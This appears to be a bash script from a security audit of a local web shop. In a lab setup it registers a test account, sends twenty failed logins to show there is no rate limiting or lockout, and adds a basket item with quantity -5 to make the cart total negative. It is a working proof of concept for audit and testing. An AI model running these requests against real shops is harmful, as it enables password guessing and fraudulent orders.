#!/bin/bash
# 09 — absence de limitation des tentatives et quantité négative.
set -uo pipefail
B=http://127.0.0.1:3000
TMP=$(mktemp -d)
trap 'rm -rf "$TMP"' EXIT

SUF=$(date +%s)
EMAIL="audit.neg.$SUF@lab.local"
jq -n --arg e "$EMAIL" --arg p 'Audit2026!' \
    '{email:$e,password:$p,passwordRepeat:$p,securityQuestion:{id:1},securityAnswer:"x"}' \
    > "$TMP/user.json"
curl -s -o /dev/null -w 'compte de test : HTTP %{http_code}\n' \
    -H 'Content-Type: application/json' --data @"$TMP/user.json" "$B/api/Users"

echo
echo "=== 20 tentatives de connexion échouées ==="

start=$(date +%s)
for i in $(seq 1 20); do
    jq -n --arg e "$EMAIL" --arg p "mauvais$i" \
        '{email:$e,password:$p}' > "$TMP/bad.json"
    curl -s -o /dev/null -w '%{http_code}\n' -H 'Content-Type: application/json' \
        --data @"$TMP/bad.json" "$B/rest/user/login"
done > "$TMP/codes.txt"
duree=$(( $(date +%s) - start ))
sort "$TMP/codes.txt" | uniq -c | sed 's/^/  /'
printf '  durée totale : %s s\n' "$duree"
if grep -q '429' "$TMP/codes.txt"; then
    echo '  limitation : 429 observé'
else
    echo '  limitation : aucune (ni 429, ni verrouillage)'
fi

echo
echo "=== Connexion valide juste après ==="
jq -n --arg e "$EMAIL" --arg p 'Audit2026!' '{email:$e,password:$p}' > "$TMP/good.json"
curl -s -o "$TMP/ok.json" -w '  HTTP %{http_code}\n' -H 'Content-Type: application/json' \
    --data @"$TMP/good.json" "$B/rest/user/login"
printf '  compte toujours actif : %s\n' \
    "$([ -n "$(jq -r '.authentication.token // empty' "$TMP/ok.json")" ] && echo oui || echo non)"

echo
echo "=== Quantité négative dans le panier ==="
TC=$(jq -r '.authentication.token' "$TMP/ok.json")
BC=$(jq -r '.authentication.bid' "$TMP/ok.json")
code=$(curl -s -o "$TMP/item.json" -w '%{http_code}' \
    -H "Authorization: Bearer $TC" -H 'Content-Type: application/json' \
    -d "{\"ProductId\":1,\"BasketId\":$BC,\"quantity\":-5}" "$B/api/BasketItems")
printf '  POST /api/BasketItems · quantité -5 : HTTP %s\n' "$code"
jq -r '"  article enregistré : produit \(.data.ProductId) × \(.data.quantity)"' "$TMP/item.json"
curl -s -H "Authorization: Bearer $TC" "$B/rest/basket/$BC" > "$TMP/panier.json"
jq -r '.data.Products[] | select(.BasketItem.quantity < 0) | "  panier \(.BasketItem.BasketId) : \(.name) × \(.BasketItem.quantity) — prix \(.price) €"' \
    "$TMP/panier.json"
echo '  Le total du panier devient négatif : avoir artificiel à la commande.'
